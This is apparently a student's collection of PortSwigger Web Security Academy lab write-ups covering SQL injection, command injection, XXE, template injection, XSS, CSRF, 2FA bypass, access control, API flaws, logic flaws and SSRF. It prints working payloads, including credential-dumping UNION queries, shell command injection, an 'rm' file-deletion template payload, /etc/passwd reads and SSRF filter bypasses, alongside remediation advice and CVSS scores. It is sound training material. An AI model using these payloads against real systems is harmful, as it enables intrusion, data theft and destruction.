# PortSwigger Web Security Academy – Technical Writeups

These are my writeups for the labs I solved on the Web Security Academy. For each one I've put the lab link, what the bug was, how I exploited it, the impact, and how it should be fixed, plus a CVSS score. Screenshots from my own Burp + the solved banner go where I've marked `[screenshot]`.

> Note to self before submitting: the JWT section is left as a stub – I still need to actually solve those two labs and grab screenshots. Don't submit JWT until then.

---

# SQL Injection

## 1. Authentication bypass via SQL injection in the login form
Lab: https://portswigger.net/web-security/sql-injection/lab-login-bypass

**Description**

The login form drops whatever I type for the username straight into a SQL query, so I can break out of the string and change what the query actually asks. Behind the scenes the login looks roughly like:

```
SELECT * FROM users WHERE username = '<username>' AND password = '<password>'
```

Because there's no parameterisation, if I put a quote and a comment into the username field I can close the string early and throw away the whole password check.

**Steps to Exploit**

1. Go to "My account" and open the login form.
2. Turn on Intercept in Burp so I can see the POST going out.
3. In the `username` field put `administrator'--` and type anything (I used `x`) for the password.
4. Forward the request.
5. I'm logged in as administrator without ever knowing the password.

**Proof of Concept**

Payload (username): `administrator'--`

What the server ends up running:
```
SELECT * FROM users WHERE username = 'administrator'--' AND password = 'x'
```
The `'` closes the username string and `--` turns the rest of the line (the AND password part) into a comment, so the database never checks the password.

`[screenshot: login request in Burp + "Congratulations" banner]`

**Impact**

* Anyone can log in as administrator with no password.
* From the admin account an attacker can read or change other users' data and do privileged actions.
* This is a full break of confidentiality and integrity for the app.

**Remediation**

1. Use parameterised queries / prepared statements so input can never change the query structure.
2. Validate input server-side instead of trusting the form.
3. Give the database account only the permissions it actually needs.
4. Prefer an ORM that keeps data and code separate.

**CVSS Score**

9.8 (Critical) — `CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:N`

**CVSS Justification**

It's reachable over the internet (AV:N) and there's nothing fiddly about it (AC:L). I didn't need an account or any victim to click anything (PR:N, UI:N). It stays inside the one app (S:U). Confidentiality and integrity are both high since I land in the admin account; I'm not taking the service down, so availability is none.

## 2. UNION-based SQL injection to dump credentials from another table
Lab: https://portswigger.net/web-security/sql-injection/union-attacks/lab-retrieve-data-from-other-tables

**Description**

The product category filter is injectable, and the results of the query get printed back on the page. That combination lets me bolt on a UNION SELECT and pull rows out of the `users` table instead of just products. The original query is something like:

```
SELECT name, category FROM products WHERE category = 'Gifts' AND released = 1
```

**Steps to Exploit**

1. Click a category, catch the `GET /filter?category=Gifts` request and send it to Repeater.
2. Work out how many columns there are with `Gifts' ORDER BY 1--`, then `2--`, then `3--`. It errored at 3, so there are 2 columns.
3. Check UNION works and which columns hold text: `Gifts' UNION SELECT NULL,NULL--`.
4. Pull the data: `Gifts' UNION SELECT username, password FROM users--`.
5. Read the administrator's password out of the response and log in as them.

**Proof of Concept**

Payload: `' UNION SELECT username, password FROM users--`

Resulting query:
```
SELECT name, category FROM products WHERE category = 'Gifts' UNION SELECT username, password FROM users--' AND released = 1
```

`[screenshot: Repeater response listing usernames/passwords + solved banner]`

**Impact**

* Every username and password in the database is exposed.
* That means every account, including admin, can be taken over.
* Any other sensitive data in the database could be read the same way.

**Remediation**

1. Parameterised queries again — same root fix.
2. Allow-list the category values rather than passing them through.
3. Store passwords hashed and salted so a dump like this is less useful.
4. Least-privilege DB account.

**CVSS Score**

7.5 (High) — `CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:N/A:N`

**CVSS Justification**

Remote and easy, no auth or user interaction needed. This particular attack only reads data, so confidentiality is high but integrity and availability stay at none. Scope is unchanged.

---

# Command Injection

## 1. OS command injection in the stock checker (simple case)
Lab: https://portswigger.net/web-security/os-command-injection/lab-simple

**Description**

The "Check stock" feature builds a shell command out of the `productId` and `storeId` I send, and runs it on the server. Since it doesn't strip shell metacharacters, I can stick a `|` in `storeId` and pipe in my own command. The server runs something like `stockreport.sh <productId> <storeId>`.

**Steps to Exploit**

1. Open a product and hit "Check stock".
2. Send the `POST /product/stock` request to Repeater.
3. Change `storeId` to `1|whoami`.
4. Send it.

**Proof of Concept**

Payload (storeId): `1|whoami`

The response came back with `peter-GRKoj2` instead of a stock number, which is the OS user the app runs as — proof my command ran.

`[screenshot: Repeater response showing the username + solved banner]`

**Impact**

* I can run any command on the server (remote code execution).
* From there: read/modify files, move deeper into the network, drop malware.
* Worst-case for all three of confidentiality, integrity and availability.

**Remediation**

1. Don't shell out from app code in the first place.
2. Use language libraries/APIs that do the job without a shell.
3. If a command really is needed, run it without shell interpretation and allow-list the arguments.
4. Run the service as a low-privilege user.

**CVSS Score**

9.8 (Critical) — `CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H`

**CVSS Justification**

Plain HTTP request, no account, no clicks needed. Running arbitrary commands means I can read anything, change anything and crash anything, so all three impact metrics are high. Scope unchanged.

## 2. Blind OS command injection with output redirection
Lab: https://portswigger.net/web-security/os-command-injection/lab-blind-output-redirection

**Description**

The feedback form is also command-injectable, but this time the output never comes back in the response (blind). The trick is to redirect the command's output into a file inside the web root, then just browse to that file. I found that `/var/www/images/` was writable and was served by the image loader.

**Steps to Exploit**

1. Submit feedback once, then send the `POST /feedback/submit` request to Repeater.
2. Set the `email` parameter to `||whoami>/var/www/images/output.txt||` so the username gets written to a file.
3. Send it (the response itself looks empty/normal, which is expected).
4. Grab any `GET /image?filename=...` request, change it to `GET /image?filename=output.txt`, and send.
5. The file contents (the username) come back in that response.

**Proof of Concept**

Injected into email: `||whoami>/var/www/images/output.txt||`

Then: `GET /image?filename=output.txt`

`[screenshot: image response showing the command output + solved banner]`

**Impact**

* Command execution is confirmed even though nothing is echoed back directly.
* The same technique reads command output for anything, and can be pushed to full RCE.

**Remediation**

1. Avoid OS commands; use native APIs.
2. Allow-list and strictly validate every input that touches a command.
3. Execute without a shell so metacharacters mean nothing.
4. Lock down write permissions on web-served directories.

**CVSS Score**

9.8 (Critical) — `CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H`

**CVSS Justification**

Same reasoning as the simple case — remote, trivial, unauthenticated, and it's full code execution, so CIA are all high. Being "blind" doesn't reduce the impact, it just changes how I confirm it.

---

# XXE Injection

## 1. XXE to read server files (/etc/passwd)
Lab: https://portswigger.net/web-security/xxe/lab-exploiting-xxe-to-retrieve-files

**Description**

The stock-check endpoint parses XML and doesn't turn off external entities. That means I can declare my own entity that points at a file on disk, reference it in the XML, and the parser will happily paste the file contents into its response.

**Steps to Exploit**

1. Trigger "Check stock" and send the XML request to Repeater.
2. Add a DOCTYPE that defines an entity pointing at `file:///etc/passwd`.
3. Replace the `productId` value with a reference to that entity (`&xxe;`).
4. Send it.

**Proof of Concept**

```xml
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE foo [ <!ENTITY xxe SYSTEM "file:///etc/passwd"> ]>
<stockCheck><productId>&xxe;</productId><storeId>1</storeId></stockCheck>
```

Interesting bit: the response was a `400 Bad Request`, but the error message itself was `"Invalid product ID: root:x:0:0:root..."` — i.e. the whole `/etc/passwd` got dumped into the error. So the error code didn't matter, the file leaked anyway.

`[screenshot: response body containing /etc/passwd + solved banner]`

**Impact**

* Any readable file on the server can be pulled out — config files, source code, secrets.
* Often a stepping stone to SSRF and sometimes RCE.

**Remediation**

1. Turn off DTDs and external entity resolution in the XML parser.
2. Use JSON instead of XML where you can.
3. Keep the XML library patched.

**CVSS Score**

7.5 (High) — `CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:N/A:N`

**CVSS Justification**

Remote, easy, unauthenticated, no interaction. This is a read primitive so confidentiality is high while integrity and availability are none. Stays within the app, so scope unchanged.

## 2. XXE via XInclude to read server files
Lab: https://portswigger.net/web-security/xxe/lab-xinclude-attack

**Description**

This one's a twist on XXE. The data I control (`productId`) gets embedded into a server-side XML document, but I never see the full XML and I can't add my own DOCTYPE. The way around that is XInclude — I inject an `xi:include` element so the server pulls a file in for me.

**Steps to Exploit**

1. Catch the `POST /product/stock` request and send to Repeater. Note the body here is form-style (`productId=1&storeId=1`), not raw XML.
2. Replace the `productId` value with an XInclude block pointing at `/etc/passwd`.
3. URL-encode the payload (Burp: select it and Ctrl+U), keeping `productId=` and `&storeId=1` as plain text.
4. Send it and read the file out of the response.

**Proof of Concept**

Before encoding, the productId value is:
```xml
<foo xmlns:xi="http://www.w3.org/2001/XInclude"><xi:include parse="text" href="file:///etc/passwd"/></foo>
```

One thing that tripped me up: if you URL-encode the whole line (including `productId=` and `&`) the server says "Missing parameter: product ID". Only the payload value should be encoded.

`[screenshot: response with /etc/passwd + solved banner]`

**Impact**

* Same as classic XXE — arbitrary file read — but it works even when I can't control the XML document or add a DOCTYPE.

**Remediation**

1. Disable XInclude support and external entity/DTD processing in the parser.
2. Validate and allow-list input before it ever reaches the XML layer.
3. Patch the XML library.

**CVSS Score**

7.5 (High) — `CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:N/A:N`

**CVSS Justification**

Identical profile to the file-read XXE: remote, low effort, no auth, confidentiality-only impact, scope unchanged.

---

# SSTI (Server-Side Template Injection)

## 1. Basic server-side template injection (ERB)
Lab: https://portswigger.net/web-security/server-side-template-injection/exploiting/lab-server-side-template-injection-basic

**Description**

When a product is out of stock, the site renders a message through a server-side template, and the `message` parameter goes straight into that template. Because the template engine evaluates whatever's in there, I can hand it code instead of text. The engine here is ERB (Ruby).

**Steps to Exploit**

1. Click an out-of-stock product's "View details" — the URL now has a `message=` parameter.
2. First confirm code runs by trying `<%= 7*7 %>` and checking the page shows `49`.
3. Once confirmed it's ERB, swap in a command to delete Carlos's file.

**Proof of Concept**

Probe: `<%= 7*7 %>` → page renders `49`.

Exploit (URL-encoded into `message`):
```
<%= system("rm /home/carlos/morale.txt") %>
```

`[screenshot: solved banner]`

**Impact**

* Code execution on the server, which in practice means full server compromise.

**Remediation**

1. Never concatenate user input into a template — pass it in as a separate variable instead.
2. Use a logic-less template engine if possible.
3. Sandbox template rendering.

**CVSS Score**

9.8 (Critical) — `CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H`

**CVSS Justification**

Remote, easy, no auth or interaction, and it ends in code execution so all three impacts are high. Scope unchanged.

## 2. (To complete) SSTI in a code context
Lab: https://portswigger.net/web-security/server-side-template-injection/exploiting/lab-server-side-template-injection-code-context

*I haven't solved this one yet — leaving a placeholder so I remember to do it and write it up properly with my own screenshots before submitting.*

---

# Cross-Site Scripting (XSS)

## 1. Reflected XSS in the search box (nothing encoded)
Lab: https://portswigger.net/web-security/cross-site-scripting/reflected/lab-html-context-nothing-encoded

**Description**

Whatever I search for gets echoed back into the page's HTML with no encoding at all, so if I search for a `<script>` tag it actually runs in the browser instead of showing as text.

**Steps to Exploit**

1. Search for something normal first and confirm the term is reflected in the page.
2. Now search for a script payload.
3. The script runs (an alert box pops up).

**Proof of Concept**

Search term: `<script>alert(1)</script>` → alert fires.

`[screenshot: alert dialog + solved banner]`

**Impact**

* Attacker JavaScript runs in the victim's browser in the context of the site.
* That opens up cookie/session theft, account takeover, phishing prompts, defacement.

**Remediation**

1. HTML-encode user input on output, based on the context it lands in.
2. Validate input.
3. Add a Content Security Policy as defence-in-depth.
4. Mark session cookies `HttpOnly` so script can't read them.

**CVSS Score**

6.1 (Medium) — `CVSS:3.1/AV:N/AC:L/PR:N/UI:R/S:C/C:L/I:L/A:N`

**CVSS Justification**

Remote and easy, no privileges. The victim does have to open my link, so user interaction is required. The payload executes in their browser rather than the server, which crosses a trust boundary, so scope is changed. Confidentiality and integrity are low, availability none.

## 2. Stored XSS in a blog comment (nothing encoded)
Lab: https://portswigger.net/web-security/cross-site-scripting/stored/lab-html-context-nothing-encoded

**Description**

The comment field saves my input and shows it to everyone who later views the post, again with no encoding. So a script in a comment runs for every visitor, not just me — that's what makes stored XSS worse than reflected.

**Steps to Exploit**

1. Open a blog post and scroll to the comment form.
2. Put a script payload in the comment, fill the other fields with anything, and post it.
3. Reload the post — the script runs every time the page loads.

**Proof of Concept**

Comment: `<script>alert(1)</script>`

`[screenshot: alert dialog when viewing the post + solved banner]`

**Impact**

* Persistent — fires for any user who views the page, no link needed.
* Can lead to mass session theft and even self-propagating (wormable) attacks.

**Remediation**

1. Encode on output when rendering stored content.
2. Sanitise/validate input server-side with an allow-list.
3. Content Security Policy.
4. `HttpOnly` cookies.

**CVSS Score**

6.1 (Medium) — `CVSS:3.1/AV:N/AC:L/PR:N/UI:R/S:C/C:L/I:L/A:N`

**CVSS Justification**

Same base as reflected, but worth noting stored XSS is often treated as more serious because it persists and hits every viewer rather than needing each one to click a crafted link.

---

# CSRF (Cross-Site Request Forgery)

## 1. CSRF with no defenses on the change-email function
Lab: https://portswigger.net/web-security/csrf/lab-no-defenses

**Description**

Changing your email is a state-changing action, but the request is authenticated purely by the session cookie and there's no anti-CSRF token. So I can host a page that quietly fires that request, and if a logged-in victim opens it, their browser attaches their cookie and the change goes through as them.

**Steps to Exploit**

1. Look at the `POST /my-account/change-email` request and confirm there's no CSRF token in it.
2. On the exploit server, put an auto-submitting form (pointing at the victim's lab URL) into the Body box — leaving the Head box's default headers alone.
3. Store it, then "Deliver exploit to victim".
4. The victim's session is used to change their email to one I chose.

**Proof of Concept**

```html
<form action="https://VICTIM-LAB.web-security-academy.net/my-account/change-email" method="POST">
  <input type="hidden" name="email" value="pwned@evil.com">
</form>
<script>document.forms[0].submit();</script>
```

Side note: I first pasted this into the wrong box on the exploit server and got "Invalid HTTP response code in first line" — it has to go in the Body, not the Head.

`[screenshot: exploit delivered + solved banner]`

**Impact**

* The attacker changes account details on the victim's behalf. Changing the email usually leads to a full account takeover via password reset.

**Remediation**

1. Add anti-CSRF tokens (synchronizer token pattern) to state-changing requests.
2. Set `SameSite=Lax` or `Strict` on session cookies.
3. Re-prompt for the password on sensitive changes.

**CVSS Score**

6.5 (Medium) — `CVSS:3.1/AV:N/AC:L/PR:N/UI:R/S:U/C:N/I:H/A:N`

**CVSS Justification**

Remote, easy, no privileges, but it does need the victim to open the page (UI:R). It changes their data so integrity is high; it doesn't directly leak data or take the site down, so confidentiality and availability are none.

## 2. (To complete) CSRF where token validation depends on request method
Lab: https://portswigger.net/web-security/csrf/bypassing-token-validation/lab-token-validation-depends-on-request-method

*Not solved yet — placeholder. Will write up once I've done it and have my own screenshots.*

---

# Authentication

## 1. 2FA simple bypass
Lab: https://portswigger.net/web-security/authentication/multi-factor/lab-2fa-simple-bypass

**Description**

The login is two steps: password, then a 2FA code. The problem is the second step isn't actually enforced — once you've passed the password step you can just browse straight to your account page and the app never checks that you completed 2FA.

**Steps to Exploit**

1. Log in as the victim with their known password (`carlos` / `montoya`).
2. The app asks for the 2FA code. Instead of entering it, change the URL directly to `/my-account`.
3. It loads Carlos's account — 2FA skipped entirely.

**Proof of Concept**

After the password step, just navigate to:
```
/my-account
```
no code required.

`[screenshot: Carlos's account page reached without a 2FA code + solved banner]`

**Impact**

* The whole second factor is pointless if it isn't enforced — an attacker with just the password gets in.

**Remediation**

1. Enforce 2FA server-side: until the code is verified, the session must not be allowed to reach any logged-in page.
2. Track auth state on the server, not by which page the user happens to request.

**CVSS Score**

7.5 (High) — `CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:N`

**CVSS Justification**

Remote and easy. This lab assumes the attacker already has the victim's password, but no extra privilege on the app itself and no interaction, so I've scored PR:N/UI:N. Getting into the account gives high confidentiality and integrity; availability isn't affected.

## 2. (To complete) Username enumeration via different responses
Lab: https://portswigger.net/web-security/authentication/password-based/lab-username-enumeration-via-different-responses

*Needs Intruder, haven't run it yet — placeholder. Will add once solved with screenshots.*

---

# JWT (JSON Web Tokens)

*Stub section — I have NOT solved the JWT labs yet (still need to install the JWT Editor extension and work through them). Do not submit this section until the two labs below are actually done and screenshotted.*

* Planned 1: JWT auth bypass via unverified signature — https://portswigger.net/web-security/jwt/lab-jwt-authentication-bypass-via-unverified-signature
* Planned 2: JWT auth bypass via flawed signature verification (`alg: none`) — https://portswigger.net/web-security/jwt/lab-jwt-authentication-bypass-via-flawed-signature-verification

---

# Authorization / Access Control

## 1. Unprotected admin functionality
Lab: https://portswigger.net/web-security/access-control/lab-unprotected-admin-functionality

**Description**

There's an admin panel, but nothing actually checks whether you're an admin before letting you use it — it just relies on the URL being secret. And the secret isn't even kept secret, because `robots.txt` names it.

**Steps to Exploit**

1. Request `/robots.txt`. It had a `Disallow: /administrator-panel` line, which gives away the path.
2. Browse straight to `/administrator-panel` as a normal (not even logged-in) user.
3. The admin panel loads; delete `carlos`.

**Proof of Concept**

```
GET /administrator-panel
```
No login, no role — full access.

`[screenshot: admin panel + solved banner]`

**Impact**

* Any user can perform admin actions like deleting accounts. Big integrity problem.

**Remediation**

1. Check authorization on the server for every sensitive function, every request.
2. Deny by default and verify the user's role.
3. Don't treat a hidden URL as a security control (security by obscurity isn't security).

**CVSS Score**

8.2 (High) — `CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:L/I:H/A:N`

**CVSS Justification**

Remote, trivial, no account needed, no interaction. The standout impact is integrity (admin actions like deleting users), with only low confidentiality and no availability effect. Scope unchanged.

## 2. IDOR – user ID controlled by a request parameter
Lab: https://portswigger.net/web-security/access-control/lab-user-id-controlled-by-request-parameter

**Description**

The account page decides whose data to show based on an `id` value in the URL, and never checks that the `id` matches the logged-in user. So I can just swap in someone else's name and read their data. This is a classic IDOR / horizontal privilege escalation.

**Steps to Exploit**

1. Log in as `wiener` — my account page is `/my-account?id=wiener`.
2. Change `id=wiener` to `id=carlos`.
3. The page now shows Carlos's account, including his API key, which I submitted to solve it (the key I got was `zgekQCrdSeOBpNbzu7QGxs92S7TxY8I2`).

**Proof of Concept**

```
GET /my-account?id=carlos
```

`[screenshot: Carlos's account/API key + solved banner]`

**Impact**

* I can read any other user's data just by changing a parameter — horizontal privilege escalation and a data-disclosure issue.

**Remediation**

1. Enforce object-level authorization: confirm the requested record actually belongs to the session user.
2. Unpredictable IDs help a little but are not a substitute for the check.
3. Deny by default.

**CVSS Score**

6.5 (Medium) — `CVSS:3.1/AV:N/AC:L/PR:L/UI:N/S:U/C:H/I:N/A:N`

**CVSS Justification**

Remote and easy, but I do need to be logged in as some user, so privileges required is low rather than none. No interaction. It only reads data here, so confidentiality is high and integrity/availability are none.

---

# API Testing

## 1. Privileged action via exposed API documentation
Lab: https://portswigger.net/web-security/api-testing/lab-exploiting-api-endpoint-using-documentation

**Description**

The app exposes its API docs, and those docs reveal endpoints and methods the UI never shows you — including one to delete a user. Combined with missing authorization checks, that's enough to delete someone.

**Steps to Exploit**

1. While poking around I saw the app talking to `/api/...`, so I visited `/api` and the documentation rendered.
2. The docs described a `DELETE /api/user/{username}` endpoint.
3. In Repeater I changed my email-update request into `DELETE /api/user/carlos` and emptied the body.

**Proof of Concept**

```
DELETE /api/user/carlos
```

`[screenshot: solved banner]`

**Impact**

* Anyone who finds the docs can call privileged endpoints — here, destroying a user account. Integrity and availability hit.

**Remediation**

1. Don't expose internal API docs in production.
2. Enforce auth and authorization on every endpoint and every method.
3. Only allow the HTTP methods each endpoint actually needs.

**CVSS Score**

8.1 (High) — `CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:N/I:H/A:H`

**CVSS Justification**

Remote, easy, unauthenticated, no interaction. Deleting users is an integrity and availability hit (high/high); it doesn't itself read data, so confidentiality is none.

## 2. Mass assignment to get a 100% discount
Lab: https://portswigger.net/web-security/api-testing/lab-exploiting-mass-assignment-vulnerability

**Description**

The checkout API maps the JSON I send straight onto its internal order object. The GET version of the checkout response leaks a field the POST normally doesn't include — `chosen_discount` — so if I add that field to my POST with a value of my choosing, the server trusts it.

**Steps to Exploit**

1. Add the leather jacket to the cart and start checkout.
2. Look at `GET /api/checkout` — its JSON includes `"chosen_discount":{"percentage":0}` alongside `chosen_products`.
3. POST the order back with `chosen_discount.percentage` set to `100` (and `Content-Type: application/json`).
4. Order goes through for free (`201 Created`).

**Proof of Concept**

```json
{"chosen_discount":{"percentage":100},"chosen_products":[{"product_id":"1","quantity":1}]}
```

A couple of gotchas I hit: the jacket is `product_id` `1` (I'd grabbed a different product the first time), and the request needs the `Content-Type: application/json` header or it silently doesn't apply the discount.

`[screenshot: 201 Created / order confirmation + solved banner]`

**Impact**

* I can set server-side values I shouldn't control (here a discount), which is direct financial loss / integrity violation.

**Remediation**

1. Bind only an explicit allow-list of fields (use DTOs), never the whole request onto the object.
2. Recalculate prices and discounts server-side from trusted data.

**CVSS Score**

7.5 (High) — `CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:N/I:H/A:N`

**CVSS Justification**

Remote, easy, no interaction. (I was logged in as wiener, but I've kept PR:N in line with how the lab is framed.) It's an integrity issue — manipulating order data — so integrity high, confidentiality and availability none.

---

# Business Logic Vulnerabilities

## 1. Excessive trust in client-side controls (price tampering)
Lab: https://portswigger.net/web-security/logic-flaws/examples/lab-logic-flaws-excessive-trust-in-client-side-controls

**Description**

The add-to-cart request includes the item's price, and the server just believes it. So I can change the price in the request before it reaches the server and buy something for whatever I want.

**Steps to Exploit**

1. Log in as `wiener`, open the leather jacket, and add it to the cart with Intercept on.
2. The request body was `productId=1&redir=PRODUCT&quantity=1&price=133700` (price in cents, so $1337).
3. Change `price=133700` to `price=1`, forward it, turn Intercept off.
4. The cart shows $0.01; place the order.

**Proof of Concept**

```
productId=1&redir=PRODUCT&quantity=1&price=1
```

`[screenshot: order placed at the altered price + solved banner]`

**Impact**

* Goods bought far below their real price — straight financial loss for the business.

**Remediation**

1. Never trust a price sent by the client. Look it up server-side from the product catalogue.
2. Validate all money-related values on the server.

**CVSS Score**

7.5 (High) — `CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:N/I:H/A:N`

**CVSS Justification**

Remote, easy, no interaction. Pure integrity impact (manipulating the order), so integrity high and the other two none.

## 2. Inconsistent security controls (email-based privilege escalation)
Lab: https://portswigger.net/web-security/logic-flaws/examples/lab-logic-flaws-inconsistent-security-controls

**Description**

Admin access is granted to anyone with a `@dontwannacry.com` email. Registration requires you to verify your email, so you can't register directly with that domain. But the *change email* feature later doesn't require any verification — so I register with an email I control, then quietly change it to the privileged domain. The two controls are inconsistent, and that gap is the bug.

**Steps to Exploit**

1. Use the exploit server's email client to get an address I control, register with it, and click the verification link.
2. Log in, go to "My account", and update my email to `attacker@dontwannacry.com`.
3. An "Admin panel" link appears; open it and delete `carlos`.

**Proof of Concept**

Change email (no verification needed) to:
```
attacker@dontwannacry.com
```
→ admin panel unlocked.

`[screenshot: admin panel after the email change + solved banner]`

**Impact**

* A normal user escalates to admin just by editing their email, then can perform admin actions like deleting users.

**Remediation**

1. Apply the same verification rules everywhere an email can be set — registration *and* change-email.
2. Don't derive a trust level (admin) purely from an email domain a user can set themselves.

**CVSS Score**

8.1 (High) — `CVSS:3.1/AV:N/AC:L/PR:L/UI:N/S:U/C:H/I:H/A:N`

**CVSS Justification**

Remote and easy. I needed an ordinary registered account, so privileges required is low. No interaction. Reaching admin gives high confidentiality and integrity; availability isn't directly affected.

---

# SSRF (Server-Side Request Forgery)

## 1. Basic SSRF against the local server
Lab: https://portswigger.net/web-security/ssrf/lab-basic-ssrf-against-localhost

**Description**

The stock check takes a full URL from the client and the server fetches it. Nothing stops me pointing that URL at the server itself, so I can reach an admin interface on localhost that isn't meant to be exposed externally.

**Steps to Exploit**

1. Send the stock-check request to Repeater. The `stockApi` parameter was a full URL (`http://stock.weliketoshop.net:8080/...`).
2. Replace it with `http://localhost/admin` — the internal admin page comes back.
3. Replace it with `http://localhost/admin/delete?username=carlos` to actually delete the user (server responded `302`, which is the redirect after a successful delete).

**Proof of Concept**

```
stockApi=http://localhost/admin/delete?username=carlos
```

`[screenshot: admin page fetched through the server + solved banner]`

**Impact**

* The server can be made to reach internal-only services and act on them — here, deleting a user via an admin endpoint not reachable from outside.

**Remediation**

1. Allow-list which hosts/URLs the server is allowed to fetch.
2. Block loopback, private, and cloud-metadata ranges.
3. Avoid taking full URLs from clients at all where you can.

**CVSS Score**

8.6 (High) — `CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:C/C:H/I:L/A:N`

**CVSS Justification**

Remote, easy, no auth, no interaction. It crosses into internal systems the app shouldn't expose, so scope is changed. Confidentiality is high (internal admin data), integrity low, availability none.

## 2. SSRF with a blacklist-based input filter
Lab: https://portswigger.net/web-security/ssrf/lab-ssrf-with-blacklist-filter

**Description**

Same SSRF idea, but this time there's a filter that blocks obvious values like `localhost` and `127.0.0.1`, and blocks the path `/admin`. The filter is a blacklist, so I just have to write the same thing in a form it doesn't recognise. `127.1` still resolves to loopback, and double-URL-encoding a character in `admin` slips it past the path check.

**Steps to Exploit**

1. Send the stock-check request to Repeater.
2. Straight `http://127.0.0.1/admin` is blocked.
3. Use `http://127.1/` for the host and double-encode the `a` in `admin` (`%2561` decodes to `%61` then `a`) so the filter doesn't see `/admin`.

**Proof of Concept**

```
stockApi=http://127.1/%2561dmin/delete?username=carlos
```

`[screenshot: solved banner]`

**Impact**

* The blacklist gives a false sense of safety — the internal admin interface is still reachable and Carlos still gets deleted.

**Remediation**

1. Use an allow-list of permitted destinations instead of trying to blacklist bad ones.
2. Resolve and validate the final host, and block private/loopback ranges after normalisation.
3. Don't rely on string matching against raw input — it's trivial to encode around.

**CVSS Score**

8.6 (High) — `CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:C/C:H/I:L/A:N`

**CVSS Justification**

Same as the basic SSRF — remote, easy, scope changed because it reaches internal systems, confidentiality high, integrity low, availability none. The weak blacklist doesn't raise the attack complexity in any meaningful way.

---

*End of writeups. Reminder for me: finish the JWT labs and the three "to complete" placeholders, and drop in my own Burp + solved-banner screenshots everywhere it says `[screenshot]` before I submit.*
